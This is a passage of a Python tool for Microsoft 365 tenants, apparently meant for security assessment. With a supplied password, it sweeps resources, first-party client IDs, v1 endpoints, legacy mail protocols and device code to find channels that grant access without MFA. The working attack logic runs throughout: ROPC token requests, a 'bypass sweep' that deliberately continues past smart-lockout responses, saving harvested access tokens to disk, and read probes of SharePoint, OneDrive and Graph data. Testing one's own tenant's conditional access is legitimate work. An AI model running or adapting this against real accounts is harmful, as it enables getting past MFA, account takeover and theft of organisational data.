        box.quit()
        return "OK", "USER/PASS accepted"
    except poplib.error_proto as exc:
        return "DENIED", str(exc)[:300]
    except Exception as exc:  # noqa: BLE001
        return "ERROR", "{}: {}".format(type(exc).__name__, exc)


def cmd_legacy(args):
    if not args.user:
        sys.exit("--user is required in legacy mode.")
    password = get_password(args.user)

    # Optional but recommended preflight: 1 request, aborts if the password is invalid.
    if not args.skip_preflight:
        print("[*] Credential preflight (1 attempt)...")
        st, _, body = request_token(args.tenant, args.client_id, args.user, password,
                                    "https://graph.microsoft.com/.default", args.timeout)
        status, code, detail = classify(body)
        print("    HTTP {} | {} | {}".format(st, code, detail))
        if status == "BAD":
            print("\n[!] Invalid password or ROPC unavailable. Aborting to avoid risking lockout.")
            print("    If the password was already validated by another channel, use --skip-preflight.")
            return 2
        jitter_sleep(args.delay)
    else:
        print("[!] Preflight skipped via --skip-preflight.")

    checks = [
        ("EWS (Basic)", legacy_ews),
        ("Autodiscover (Basic)", legacy_autodiscover),
        ("ActiveSync (Basic)", legacy_eas),
        ("SMTP AUTH (587/STARTTLS)", legacy_smtp),
        ("IMAP (993)", legacy_imap),
        ("POP (995)", legacy_pop),
    ]
    print("\n[*] Legacy protocols")
    print("    {:<28} {:<10} {}".format("PROTOCOL", "RESULT", "DETAIL"))
    print("    " + "-" * 100)
    results = []
    for name, fn in checks:
        try:
            if fn in (legacy_smtp, legacy_imap, legacy_pop):
                status, detail = fn(args.user, password, args.timeout)
                http = "-"
            else:
                st, hdrs, body = fn(args.user, password, args.timeout)
                http = st
                if name.startswith("EWS"):
                    ok = st == 200
                elif name.startswith("Autodiscover"):
                    ok = st == 200 and "Autodiscover" in body
                else:
                    ok = st == 200
                status = "OK" if ok else "DENIED"
                wa = hdrs.get("www-authenticate", "")
                detail = "HTTP {}{}".format(st, " | WWW-Authenticate: " + wa if wa else "")
            print("    {:<28} {:<10} {}".format(name, status, str(detail)[:120]))
            results.append({"protocol": name, "status": status, "http": http, "detail": str(detail)[:600]})
        except Exception as exc:  # noqa: BLE001
            print("    {:<28} {:<10} {}".format(name, "ERROR", "{}: {}".format(type(exc).__name__, exc)))
            results.append({"protocol": name, "status": "ERROR", "http": "-", "detail": str(exc)[:600]})
        jitter_sleep(min(args.delay, 2.0))

    print("\n[note] OK on a legacy protocol = password accepted without MFA on that protocol.")
    print("       DENIED with HTTP 401 may be basic auth disabled OR MFA/CA required;")
    print("       confirm via the WWW-Authenticate header and the tenant sign-in logs.")
    if args.report:
        write_report(args.report, {"tenant": args.tenant, "user": args.user, "mode": "legacy",
                                   "recon": None, "results": [], "legacy": results})
    return 0


# ---------------------------------------------------------------------------
# devicecode
# ---------------------------------------------------------------------------
def cmd_devicecode(args):
    if not args.resource:
        sys.exit("--resource is required (e.g. graph, arm, aadgraph, devops).")
    res = None
    for item in RESOURCES + EXTENDED_RESOURCES:
        if item["key"] == args.resource.lower():
            res = item
            break
    az = None
    if res and "{sp_host}" in res["scope"]:
        az = azmap_lookup(args.tenant, args.timeout, enabled=not args.no_azmap, quiet=True)
    scope = res["scope"].format(sp_host=sp_host_for(args.tenant, args.sharepoint_host, az)) if res else args.resource
    print("[*] Device code | tenant={} client={}".format(args.tenant, args.client_id))
    print("[*] Scope: {}".format(scope))
    st, _, body = post_form(
        DEVICECODE_URL.format(tenant=args.tenant),
        {"client_id": args.client_id, "scope": scope + " openid profile offline_access"},
        timeout=args.timeout,
    )
    try:
        dc = json.loads(body)
    except Exception:  # noqa: BLE001
        print("[!] Failed to start device code: HTTP {} {}".format(st, body[:300]))
        return 2
    if "user_code" not in dc:
        print("[!] Unexpected response: {}".format(body[:300]))
        return 2
    print("\n    Open  : {}".format(dc.get("verification_uri")))
    print("    Code  : {}".format(dc.get("user_code")))
    print("\n    If the browser asks for MFA, this resource is protected: cancel (Ctrl+C)")
    print("    and record it as MFA REQUIRED. If it completes without MFA, the token is issued.\n")

    interval = int(dc.get("interval", 5))
    deadline = time.time() + int(dc.get("expires_in", 900))
    while time.time() < deadline:
        time.sleep(interval)
        st, _, body = post_form(
            TOKEN_URL.format(tenant=args.tenant),
            {
                "client_id": args.client_id,
                "grant_type": "urn:ietf:params:oauth:grant-type:device_code",
                "device_code": dc["device_code"],
            },
            timeout=args.timeout,
        )
        payload = {}
        try:
            payload = json.loads(body)
        except Exception:  # noqa: BLE001
            pass
        if payload.get("access_token"):
            print("[+] TOKEN ISSUED without MFA for {}".format(scope))
            print("    expires_in={}s scope={}".format(payload.get("expires_in"), payload.get("scope", "")[:200]))
            if payload.get("refresh_token"):
                print("    refresh_token present: yes (not shown)")
            return 0
        err = payload.get("error", "")
        if err == "authorization_pending":
            continue
        if err == "slow_down":
            interval += 5
            continue
        if err in ("authorization_declined", "expired_token", "bad_verification_code"):
            print("[!] Flow ended: {}".format(err))
            return 2
        print("[!] Error: {} | {}".format(err, str(payload.get("error_description", ""))[:300]))
        return 2
    print("[!] Device code expired without completion.")
    return 2


# ---------------------------------------------------------------------------
# spo
# ---------------------------------------------------------------------------
SPO_CHECKS = [
    ("web", "/_api/web"),
    ("site", "/_api/site"),
    ("subsites", "/_api/web/webs"),
    ("lists", "/_api/web/lists"),
    ("search", "/_api/search/query?querytext='*'&rowlimit=10"),
]


def spo_get(host, token, path, timeout):
    url = "https://{}{}".format(host, path)
    st, hdrs, body = http_request(
        url,
        headers={
            "Authorization": "Bearer " + token,
            "Accept": "application/json;odata=nometadata",
            "User-Agent": UA,
        },
        timeout=timeout,
    )
    return url, st, hdrs, body


def spo_snippet(path, st, body):
    if st == 401:
        return "token rejected by the host (wrong audience/host or invalid token)"
    if st == 403:
        return "valid token, no permission on this endpoint"
    if st != 200:
        return "HTTP {}".format(st)
    try:
        data = json.loads(body)
    except Exception:  # noqa: BLE001
        return "HTTP 200 (non-JSON response)"
    if path.rstrip("/") == "/_api/web":
        return "Title={} Url={}".format(data.get("Title"), data.get("Url"))
    if path.rstrip("/") == "/_api/site":
        return "Url={}".format(data.get("Url"))
    if isinstance(data, dict) and isinstance(data.get("value"), list):
        return "items={}".format(len(data["value"]))
    return "HTTP 200"


def cmd_spo(args):
    if not args.user:
        sys.exit("--user is required in spo mode.")
    print("[*] SharePoint | tenant={} user={}".format(args.tenant, args.user))

    # host resolved before asking for the password: azmap needs no credential
    az = azmap_lookup(args.tenant, args.timeout, enabled=not args.no_azmap, quiet=True)
    if az:
        derived = azmap_hosts(az)
        print("[*] azmap.dev: tenant_name={} tenant_id={} brand={}".format(
            az.get("tenant_name"), az.get("tenant_id"), az.get("brand_name")))
        print("    org={} | spo={} | onedrive={}".format(
            derived["org"], derived["sharepoint"], derived["onedrive"]))
    elif not args.no_azmap:
        print("[!] azmap.dev no response; trying Graph/DNS.")
    host, origin = resolve_spo_host(args.tenant, args.sharepoint_host, None, args.timeout, az)
    if host:
        print("[*] SharePoint host: {} ({})".format(host, origin))

    password = get_password(args.user)
    graph_token = None
    if args.skip_preflight:
        print("[!] Graph preflight skipped via --skip-preflight.")
    else:
        print("\n[*] Graph preflight (1 attempt) to validate the credential...")
        st, _, body = request_token(args.tenant, args.client_id, args.user, password,
                                    "https://graph.microsoft.com/.default", args.timeout)
        status, code, detail = classify(body)
        print("    HTTP {} | {} | {}".format(st, code, detail))
        payload = parse_token(body)
        if payload:
            graph_token = payload["access_token"]
        if status == "BAD":
            print("\n[!] Invalid/unavailable credential. Aborting (avoids lockout).")
            return 2
        jitter_sleep(args.delay)

    if not host:
        host, origin = resolve_spo_host(args.tenant, args.sharepoint_host, graph_token, args.timeout, az)
        print("\n[*] SharePoint host: {} ({})".format(host or "NOT FOUND", origin))
    if not host:
        print("    Candidates tested: {}".format(", ".join(candidate_spo_hosts(args.tenant, az))))
        print("    Alternatives:")
        print("      - Graph: GET /v1.0/sites/root?$select=siteCollection -> siteCollection.hostname")
        print("      - SharePoint admin center: https://<prefixo>-admin.sharepoint.com")
        print("      - provide it manually: --sharepoint-host <prefix>.sharepoint.com")
        print("      - without SharePoint provisioned, 500011 is expected (not a gap)")
        return 2

    scope = "https://{}/.default".format(host)
    print("\n[*] Token for {}".format(scope))
    st, _, body = request_token(args.tenant, args.client_id, args.user, password, scope, args.timeout)
    status, code, detail = classify(body)
    print("    HTTP {} | {} | {}".format(st, code, detail))
    payload = parse_token(body)
    if not payload:
        if code == "AADSTS500011":
            print("\n[!] Resource principal does not exist for this host.")
            print("    SharePoint only accepts https://<prefix>.sharepoint.com (root site)")
            print("    and https://<prefix>-my.sharepoint.com (OneDrive). The email domain does not work.")
            print("    Confirm the real hostname via Graph /sites/root or the SharePoint admin center.")
        return 2

    token = payload["access_token"]
    results = [{"key": "sharepoint_token", "host": host, "scope": scope, "status": "TOKEN",
                "code": code, "detail": detail}]
    print("\n[*] Read-only probes on https://{}".format(host))
    print("    {:<10} {:<5} {}".format("ENDPOINT", "HTTP", "RESULT"))
    print("    " + "-" * 90)
    for name, path in SPO_CHECKS:
        url, st, hdrs, body = spo_get(host, token, path, args.timeout)
        snippet = spo_snippet(path, st, body)
        print("    {:<10} {:<5} {}".format(name, st, snippet[:100]))
        results.append({"key": name, "url": url, "status": st, "detail": snippet})
        jitter_sleep(min(args.delay, 1.5))

    if args.onedrive:
        prefix = host[: -len(".sharepoint.com")] if host.endswith(".sharepoint.com") else host.split(".")[0]
        od_host = prefix + "-my.sharepoint.com"
        od_scope = "https://{}/.default".format(od_host)
        print("\n[*] OneDrive | {} | {}".format(od_host, od_scope))
        st, _, body = request_token(args.tenant, args.client_id, args.user, password, od_scope, args.timeout)
        status, code, detail = classify(body)
        print("    HTTP {} | {} | {}".format(st, code, detail))
        payload = parse_token(body)
        if payload:
            for name, path in (("me", "/_api/v2.0/me"), ("drive", "/_api/v2.0/me/drive/root/children")):
                url, st, hdrs, body = spo_get(od_host, payload["access_token"], path, args.timeout)
                snippet = spo_snippet(path, st, body)
                print("    {:<10} {:<5} {}".format(name, st, snippet[:100]))
                results.append({"key": "onedrive_" + name, "url": url, "status": st, "detail": snippet})
                jitter_sleep(min(args.delay, 1.5))

    print("\n[*] Reading the result")
    print("    token issued + web 200   => real access to the root site without MFA (finding)")
    print("    token 50076              => MFA/CA blocked SharePoint")
    print("    token 500011             => wrong host or SPO not provisioned")
    print("    web 401 with token       => wrong audience/host")
    print("    web 403 with token       => valid token, no permission on the site")

    if args.report:
        write_report(args.report, {"tenant": args.tenant, "user": args.user, "mode": "spo",
                                   "azmap": az, "host": host, "host_source": origin,
                                   "scope": scope, "results": results})
    return 0


# ---------------------------------------------------------------------------
# check-all
# ---------------------------------------------------------------------------
# First-party public clients (FOCI). Source: Secureworks known-foci-clients.csv
# and "Verify first-party Microsoft applications in sign-in reports"
# (learn.microsoft.com). Each is a distinct service principal: it changes the
# "client app" evaluated by CA and the set of pre-consented permissions.
CLIENTS = [
    {"id": "d3590ed6-52b3-4102-aeff-aad2292ab01c", "label": "Microsoft Office", "note": "desktop, broad scopes"},
    {"id": "04b07795-8ddb-461a-bbee-02f9e1bf7b46", "label": "Azure CLI", "note": "FOCI"},
    {"id": "1950a258-227b-4e31-a9cf-717495945fc2", "label": "Azure PowerShell", "note": "FOCI"},
    {"id": "1fec8e78-bcec-4aaf-ab1b-5451cc387264", "label": "Microsoft Teams", "note": "FOCI"},
    {"id": "27922004-5251-4030-b22d-91ecd9a37ea4", "label": "Outlook Mobile", "note": "FOCI"},
    {"id": "ab9b8c07-8f02-4f72-87fa-80105867a763", "label": "OneDrive SyncEngine", "note": "FOCI"},
    {"id": "872cd9fa-d31f-45e0-9eab-6e460a02d1f1", "label": "Visual Studio", "note": "FOCI"},
    {"id": "af124e86-4e96-495a-b70a-90f90ab96707", "label": "OneDrive iOS", "note": "FOCI"},
    {"id": "00b41c95-dab0-4487-9791-b9d2c32c80f2", "label": "Office 365 Management", "note": "FOCI"},
    {"id": "26a7ee05-5602-4d76-a7ba-eae8b7b67941", "label": "Windows Search", "note": "FOCI"},
    {"id": "4813382a-8fa7-425e-ab75-3b753aab3abb", "label": "Microsoft Authenticator", "note": "FOCI, ROPC tends to fail"},
]

# v1-format audiences (resource=), a distinct issuance path from v2 scope=.
RESOURCE_V1 = {
    "graph": "https://graph.microsoft.com",
    "aadgraph": "https://graph.windows.net",
    "arm": "https://management.azure.com/",
    "exchange": "https://outlook.office365.com",
    "sharepoint": "https://{sp_host}",
    "devops": "499b84ac-1321-427f-aa17-267ca6975798",
    "outlook_rest": "https://outlook.office.com",
    "asm": "https://management.core.windows.net",
    "teams": "https://api.spaces.skype.com",
}

CANARY_KEYS = ["graph", "exchange", "arm", "aadgraph", "sharepoint", "devops"]
RANK = {"TOKEN": 4, "MFA": 3, "BLOCKED": 2, "OTHER": 1, "BAD": 0}
STATUS_TAG = {"TOKEN": "[+] TOKEN", "MFA": "[-] MFA", "BLOCKED": "[-] CA",
              "OTHER": "[?] others", "BAD": "[!] fail"}


def short_target(scope):
    """Shorten the target to fit the column: strip https:// and /.default."""
    s = scope or ""
    if s.endswith("/.default"):
        s = s[: -len("/.default")]
    for prefix in ("https://", "http://"):
        if s.startswith(prefix):
            s = s[len(prefix):]
    return s


def short_clients(names, limit=3):
    names = sorted(set(names))
    if len(names) <= limit:
        return ", ".join(names)
    return "{} and +{} (all {} clients)".format(", ".join(names[:limit]), len(names) - limit, len(names))


def upn_plausible(user):
    if not user or user.count("@") != 1:
        return False
    local, domain = user.split("@")
    if not local or " " in local or "." not in domain:
        return False
    return True


def cmd_check_all(args):
    if args.skip_preflight:
        sys.exit("--check-all requires the preflight: it is the gate that prevents lockout when multiplying attempts.")
    if not args.user:
        sys.exit("--user <upn> is required in check-all.")
    tenant = args.tenant
    user = args.user
    sp_host = sp_host_for(tenant, args.sharepoint_host)

    clients = list(CLIENTS)
    if args.client_ids:
        for cid in [c.strip() for c in args.client_ids.split(",") if c.strip()]:
            if not any(c["id"].lower() == cid.lower() for c in clients):
                clients.append({"id": cid, "label": "custom", "note": "--client-ids"})
    primary = args.client_id
    resources = list(RESOURCES) + list(EXTENDED_RESOURCES)
    by_key = {r["key"]: r for r in resources}
    canaries = [k for k in CANARY_KEYS if k in by_key]
    v1_keys = [k for k in RESOURCE_V1 if k in by_key]

    # graph is covered by the preflight, so phase 2 spends len(resources) - 1.
    # Legacy does not count toward the token budget (they are protocol requests).
    est_tokens = 1 + (len(resources) - 1) + len(clients) * len(canaries) + len(v1_keys)
    est_legacy = 0 if args.skip_legacy else 6
    print("[*] CHECK-ALL | tenant={} user={}".format(tenant, user))
    print("[*] Clients: {} | Resources: {} | Canaries: {} | v1: {}".format(
        len(clients), len(resources), len(canaries), len(v1_keys)))

    if args.dry_run:
        print("\n[*] Plan (no request will be sent)")
        print("    0. public recon             : azmap + getuserrealm + OpenID (3 req)")
        print("    1. preflight (gate)         : 1 ROPC Graph with {}".format(primary))
        print("    2. v2 matrix (scope)        : {} resources x primary client".format(len(resources)))
        for res in resources:
            print("         - {:<14} {}".format(res["key"], res["scope"].format(sp_host=sp_host)))
        print("    3. client-id sweep          : {} clients x {} canaries".format(len(clients), len(canaries)))
        for cli in clients:
            print("         - {:<26} {} ({})".format(cli["label"][:26], cli["id"], cli["note"]))
        print("    4. endpoint v1 (resource=)  : {}".format(", ".join(v1_keys)))
        print("    5. legacy protocols         : EWS, Autodiscover, EAS, SMTP, IMAP, POP")
        print("    6. device code              : {}".format("1 interactive flow" if args.devicecode else "disabled (use --devicecode)"))
        print("\n    estimated budget: ~{} token requests + {} legacy = {} | cap: {} | delay: {:.1f}s".format(
            est_tokens, est_legacy, est_tokens + est_legacy, args.max_requests, args.delay))
        print("    [i] the SharePoint host at runtime comes from the azmap tenant_name")
        print("\n[dry-run] No request sent.")
        return 0

    if not upn_plausible(user):
        print("\n[!] Invalid UPN: {}".format(user))
        print("    Provide a real tenant UPN. A nonexistent UPN returns 50034 and aborts at the preflight.")
        return 2

    # ---------- 0. recon ----------
    print("\n[0] Public recon")
    st, _, body = http_request(
        REALM_URL + "?" + urllib.parse.urlencode({"login": "probe@" + tenant, "json": "1"}),
        timeout=args.timeout)
    realm = {}
    try:
        realm = json.loads(body)
    except Exception:  # noqa: BLE001
        pass
    if realm:
        print("    NameSpaceType : {}".format(realm.get("NameSpaceType")))
        print("    CloudInstance : {}".format(realm.get("CloudInstanceName")))
        print("    Federation    : {}".format(realm.get("FederationBrandName") or "-"))
    else:
        print("    [!] getuserrealm HTTP {} (invalid tenant?)".format(st))

    az = azmap_lookup(tenant, args.timeout, enabled=not args.no_azmap, quiet=True)
    if az:
        derived = azmap_hosts(az)
        sp_host = sp_host_for(tenant, args.sharepoint_host, az)
        print("    tenant_name   : {} (tenant_id {})".format(az.get("tenant_name"), az.get("tenant_id")))
        print("    sharepoint    : {}".format(derived["sharepoint"]))
        print("    onedrive      : {}".format(derived["onedrive"]))
        for res in resources:
            if "{sp_host}" in res["scope"]:
                res["scope"] = res["scope"].format(sp_host=sp_host)
    else:
        print("    [!] azmap unavailable; SharePoint by heuristic ({})".format(sp_host))
        for res in resources:
            if "{sp_host}" in res["scope"]:
                res["scope"] = res["scope"].format(sp_host=sp_host)

    password = get_password(user)
    ctx = {"tenant": tenant, "user": user, "password": password, "timeout": args.timeout,
           "delay": args.delay, "max_requests": args.max_requests, "requests": 0,
           "results": [], "tokens": {}, "abort": None, "bad": 0, "sp_host": sp_host,
           "valid_signal": False, "lockout_seen": 0}

    # ---------- 1. preflight ----------
    print("\n[1] Preflight (gate) - 1 attempt")
    payload = attempt_token(ctx, primary, "Microsoft Office", "https://graph.microsoft.com/.default", "graph", "v2", force=True)
    last = ctx["results"][-1] if ctx["results"] else {}
    code = last.get("code")
    status = last.get("status")

    # The gate is the CREDENTIAL, not the token. 50076/50079/50158/53003 mean the
    # password is correct and only MFA/CA blocked that resource: exactly the
    # scenario this test investigates, so the sweep continues.
    if ctx["abort"] or status == "BAD":
        print("\n[!] Preflight rejected the credential ({}). Aborting before multiplying attempts.".format(code))
        if code in ("AADSTS50126", "AADSTS50034"):
            print("    Invalid password or UPN. Confirm the credential before retrying.")
        elif code == "AADSTS50053":
            print("    Account in smart lockout. Wait for the lockout to expire.")
        print("    Total password requests sent: {}".format(ctx["requests"]))
        if args.report:
            write_report(args.report, {"tenant": tenant, "user": user, "mode": "check-all",
                                       "azmap": az, "aborted": "preflight", "results": ctx["results"],
                                       "legacy_authoritative": args.legacy_authoritative})
        return 2

    if payload:
        print("    -> valid credential AND token issued without MFA")
    else:
        print("    -> VALID credential; MFA/CA blocked only Graph ({}).".format(code))
        print("       Continuing to the other resources and protocols: this is where the gap lives.")

    # ---------- 2. v2 matrix ----------
    print("\n[2] v2 matrix (scope) - client {}".format(primary))
    for res in resources:
        if res["key"] == "graph":
            continue  # covered by the preflight
        attempt_token(ctx, primary, "Microsoft Office", res["scope"], res["key"], "v2")
        if ctx["abort"]:
            break

    # ---------- 3. client-id sweep ----------
    if not ctx["abort"]:
        print("\n[3] client-id sweep x canaries")
        print("    {:<26} {:<30} {}".format("CLIENT", "CANARY", "RESULT"))
        print("    " + "-" * 88)
        for cli in clients:
            if ctx["abort"]:
                break
            for key in canaries:
                res = by_key[key]
                scope = res["scope"]
                before = len(ctx["results"])
                attempt_token(ctx, cli["id"], cli["label"], scope, key, "v2", quiet=True)
                got = ctx["results"][before:] if len(ctx["results"]) > before else []
                if got:
                    r = got[-1]
                    print("    {:<26} {:<30} {} {}".format(cli["label"][:26], key, STATUS_TAG.get(r["status"], "?"), r["code"]))
                if ctx["abort"]:
                    break

    # ---------- 4. endpoint v1 ----------
    if not ctx["abort"]:
        print("\n[4] v1 endpoint (resource=) - distinct issuance path")
        for key in v1_keys:
            if ctx["abort"]:
                break
            raw = RESOURCE_V1[key]
            resource = raw.format(sp_host=sp_host) if "{sp_host}" in raw else raw
            attempt_token(ctx, primary, "Microsoft Office", resource, key, "v1")

    # ---------- 5. legacy ----------
    legacy_results = []
    if not ctx["abort"] and not args.skip_legacy:
        print("\n[5] Legacy protocols")
        legacy_results = run_legacy_checks(user, password, args.timeout, args.delay)

    # ---------- 6. device code ----------
    dc_result = None
    if not ctx["abort"] and args.devicecode:
        print("\n[6] Device code (interactive)")
        print("    Requires completing the browser login. If it asks for MFA, the resource is protected.")
        dc_result = devicecode_probe(tenant, primary, "https://graph.microsoft.com/.default", args.timeout)

    # ---------- probes ----------
    probe_results = []
    if args.probe and ctx["tokens"]:
        print("\n[*] Read-only probes with the obtained tokens")
        seen = set()
        for (cid, key), token in ctx["tokens"].items():
            if key in seen:
                continue
            res = by_key.get(key)
            if not res or not res.get("probes"):
                continue
            seen.add(key)
            print("    [{}]".format(res["label"]))
            for probe in run_probes(res, token, tenant, sp_host, args.timeout):
                flag = "OK " if probe["ok"] else "no "
                print("      {} {:<3} {} {}".format(flag, probe["http"], probe["url"][:80], probe["snippet"]))
                probe_results.append({"resource": key, **probe})
                jitter_sleep(min(args.delay, 1.5))

    # ---------- summary ----------
    print_summary(ctx, legacy_results)

    if args.save_tokens and ctx["tokens"]:
        path = os.path.expanduser(args.save_tokens)
        out = {"tenant": tenant, "user": user, "obtained_at": now_utc(),
               "tokens": [{"client_id": c, "resource": k, "access_token": v}
                          for (c, k), v in ctx["tokens"].items()]}
        with open(path, "w", encoding="utf-8") as fh:
            json.dump(out, fh)
        os.chmod(path, 0o600)
        print("\n[*] Tokens saved to {} (0600). Delete them when the test is done.".format(path))

    if args.report:
        write_report(args.report, {"tenant": tenant, "user": user, "mode": "check-all",
                                   "azmap": az, "sharepoint_host": sp_host,
                                   "requests": ctx["requests"], "aborted": ctx["abort"],
                                   "results": ctx["results"], "legacy": legacy_results,
                                   "devicecode": dc_result, "probes": probe_results,
                                   "legacy_authoritative": args.legacy_authoritative})
    return 0


def attempt_token(ctx, client_id, client_label, scope, resource_key, endpoint="v2", force=False, quiet=False):
    """One token attempt with budget, abort and logging. Returns payload or None."""
    if ctx["abort"] or (not force and ctx["requests"] >= ctx["max_requests"]):
        return None
    if endpoint == "v1":
        st, _, body = post_form(
            LOGIN + "/" + ctx["tenant"] + "/oauth2/token",
            {"client_id": client_id, "grant_type": "password", "username": ctx["user"],
             "password": ctx["password"], "resource": scope},
            timeout=ctx["timeout"])
        shown = "resource=" + scope
    else:
        st, _, body = request_token(ctx["tenant"], client_id, ctx["user"], ctx["password"], scope, ctx["timeout"])
        shown = "scope=" + scope
    ctx["requests"] += 1
    status, code, detail = classify(body)
    payload = parse_token(body)
    if payload:
        status = "TOKEN"
        detail = "token issued without MFA"
        ctx["tokens"][(client_id, resource_key)] = payload["access_token"]
    # A token, an MFA challenge or a CA block (e.g. AADSTS53003) all PROVE the
    # password is correct. Smart lockout only counts WRONG-password attempts, so
    # once the credential is proven valid a later AADSTS50053 is not worsened by
    # continuing, and must not abort the bypass sweep.
    if status in ("TOKEN", "MFA", "BLOCKED"):
        ctx["valid_signal"] = True
    rec = {"client_id": client_id, "client": client_label, "resource": resource_key,
           "endpoint": endpoint, "target": scope, "http": st, "status": status,
           "code": code, "detail": detail}
    ctx["results"].append(rec)
    if not quiet:
        prefix = "resource=" if endpoint == "v1" else ""
        print("    {:<14} {:<46} {} {}".format(
            resource_key, (prefix + short_target(scope))[:46], STATUS_TAG.get(status, "?"), code))
    if code == "AADSTS50053":
        if ctx["valid_signal"]:
            # Credential already proven valid (token / MFA / CA block). A correct
            # password does not feed smart lockout, so this is noise on one
            # client_id, not an account lockout: log it and keep sweeping for a
            # bypass. Stop only if it repeats, to avoid pointless traffic.
            ctx["lockout_seen"] += 1
            if ctx["lockout_seen"] == 1:
                print("\n[!] AADSTS50053 seen, but the credential is already proven valid "
                      "(CA/MFA). A correct password is not counted by smart lockout; "
                      "logging and continuing the sweep.")
            if ctx["lockout_seen"] >= 3:
                ctx["abort"] = "repeated smart lockout (AADSTS50053) after valid credential"
                print("\n[!] Repeated AADSTS50053; stopping the sweep (credential already confirmed valid).")
            ctx["bad"] = 0
        else:
            ctx["abort"] = "smart lockout (AADSTS50053)"
            print("\n[!] Smart lockout detected. Aborting immediately.")
    elif status == "BAD":
        ctx["bad"] += 1
        if ctx["bad"] >= 2:
            ctx["abort"] = "2 consecutive credential failures"
            print("\n[!] Two credential failures in a row. Aborting to avoid a lockout.")
    else:
        ctx["bad"] = 0
    jitter_sleep(ctx["delay"])
    return payload


def run_legacy_checks(user, password, timeout, delay):
    """Run the legacy protocols and return the results."""
    checks = [
        ("EWS (Basic)", legacy_ews),
        ("Autodiscover (Basic)", legacy_autodiscover),
        ("ActiveSync (Basic)", legacy_eas),
        ("SMTP AUTH (587/STARTTLS)", legacy_smtp),
        ("IMAP (993)", legacy_imap),
        ("POP (995)", legacy_pop),
    ]
    print("    {:<28} {:<10} {}".format("PROTOCOL", "RESULT", "DETAIL"))
    print("    " + "-" * 100)
    results = []
    for name, fn in checks:
        try:
            if fn in (legacy_smtp, legacy_imap, legacy_pop):
                status, detail = fn(user, password, timeout)
            else:
                st, hdrs, body = fn(user, password, timeout)
                status = "OK" if st == 200 else "DENIED"
                wa = hdrs.get("www-authenticate", "")
                detail = "HTTP {}{}".format(st, " | " + wa if wa else "")
        except Exception as exc:  # noqa: BLE001
            status, detail = "ERROR", "{}: {}".format(type(exc).__name__, exc)
        print("    {:<28} {:<10} {}".format(name, status, str(detail)[:110]))
        results.append({"protocol": name, "status": status, "detail": str(detail)[:600]})
        jitter_sleep(min(delay, 2.0))
    return results


def devicecode_probe(tenant, client_id, scope, timeout):
    """Non-interactive device code: start the flow and return the code to the user."""
    st, _, body = post_form(DEVICECODE_URL.format(tenant=tenant),
                            {"client_id": client_id, "scope": scope + " openid profile offline_access"},
                            timeout=timeout)
    try:
        dc = json.loads(body)
    except Exception:  # noqa: BLE001
        return {"error": "invalid response", "http": st}
    if "user_code" not in dc:
        return {"error": dc.get("error_description") or "no user_code", "http": st}
    print("    Abra : {}".format(dc.get("verification_uri")))
    print("    Code  : {}".format(dc.get("user_code")))
    print("    (complete it in the browser; if it asks for MFA, the resource is protected)")
    return {"verification_uri": dc.get("verification_uri"), "user_code": dc.get("user_code"),
            "expires_in": dc.get("expires_in")}


def print_summary(ctx, legacy_results):
    results = ctx["results"]
    print("\n[*] SUMMARY")
    print("    token requests: {} (cap {})".format(ctx["requests"], ctx["max_requests"]))
    if ctx["abort"]:
        print("    ABORTED: {}".format(ctx["abort"]))

    gaps = [r for r in results if r["status"] == "TOKEN"]
    mfa = sorted({r["resource"] for r in results if r["status"] == "MFA"})
    blocked = sorted({r["resource"] for r in results if r["status"] == "BLOCKED"})
    other = sorted({r["resource"] for r in results if r["status"] == "OTHER"})

    if gaps:
        print("\n    [+] GAPS (token issued without MFA)")
        seen = {}
        for r in gaps:
            seen.setdefault(r["resource"], []).append(r["client"])
        for key, who in seen.items():
            print("        {:<14} {}".format(key, short_clients(who)))
    else:
        print("\n    [+] No token issued: CA covered all tested resources.")

    print("    [-] MFA required    : {}".format(", ".join(mfa) or "-"))
    print("    [-] Blocked by CA   : {}".format(", ".join(blocked) or "-"))
    print("    [?] Others          : {}".format(", ".join(other) or "-"))

    if legacy_results:
        ok = [r["protocol"] for r in legacy_results if r["status"] == "OK"]
        print("    [legacy] accepted password: {}".format(", ".join(ok) or "none"))

    if gaps:
        print("\n    [!] A token does not prove data access: run with --probe to read /me, /users,")
        print("        /subscriptions, EWS etc., and only then treat it as a finding.")


# Preflight AADSTS codes that PROVE the credential is wrong (not merely blocked
# by MFA/CA): invalid username/password and unknown user. A locked account
# (50053), expired (50055) or disabled (50057) account is NOT a false positive —
# the password may well be right — so those are left out deliberately.
# Codes that conclusively prove the password is WRONG (so the original finding was
# a false positive). Deliberately excludes "valid password, unusable account"
# codes — 50055 (expired), 50057 (disabled), 50053 (smart lockout) — where the
# credential is real and must NOT be flagged a false positive.
INVALID_CREDENTIAL_CODES = {"AADSTS50126", "AADSTS50034"}


# Exchange Online rejects an SMTP AUTH login with "535" plus an enhanced status
# code whose trailing message disambiguates the cause. Only a genuine
# wrong-password rejection proves the credential invalid; every other variant is
# an account- or policy-level problem that says NOTHING about whether the
# password is correct, so it must stay inconclusive (never a false positive).
#   - wrong_password : 5.7.3, or 5.7.139 "credentials were incorrect" -> INVALID.
#   - account_issue  : 5.7.139 "account has an issue" -> account disabled/blocked
#                      /licensing; password may well be right. Inconclusive.
#   - auth_disabled  : 5.7.139 "basic authentication is disabled"/not enabled ->
#                      SMTP AUTH turned off for the tenant/user. Inconclusive.
#   - policy_block   : 5.7.139 "did not meet the criteria ..." -> Conditional
#                      Access / security defaults. Inconclusive.
#   - other          : any other denial. Inconclusive.
def classify_smtp_denial(detail):
    """Map an SMTP AUTH DENIED detail string to (category, human_label)."""
    d = str(detail).lower()
    if "5.7.3 " in d or d.rstrip().endswith("5.7.3"):
        return "wrong_password", "invalid credential (password refused)"
    if "5.7.139" in d:
        if "account has an issue" in d:
            return "account_issue", "account blocked/disabled - inconclusive for password"
        if ("credentials were incorrect" in d or "username or password" in d
                or "incorrect credentials" in d):
            return "wrong_password", "invalid credential (password refused)"
        if ("basic authentication is disabled" in d
                or "authentication is not enabled" in d
                or "not enabled for the user" in d
                or "smtpclientauthentication" in d):
            return "auth_disabled", "SMTP AUTH disabled - inconclusive"
        if "criteria to be authenticated" in d or "did not meet the criteria" in d:
            return "policy_block", "blocked by Conditional Access/policy - inconclusive"
    return "other", "denied - inconclusive"


def compute_verdict(data):
    """Derive the machine-readable verdict from a run's results.

    Returns a dict with:
      false_positive   - the credential is wrong (invalid password / unknown user)
      credential_valid - the password is valid (a token, MFA or CA-block signal)
      mfa_bypass       - valid AND at least one channel accepted the password
                         without completing MFA (a token issued without MFA, or a
                         legacy protocol that accepted the login)
      token_gaps       - resources that issued a token without MFA
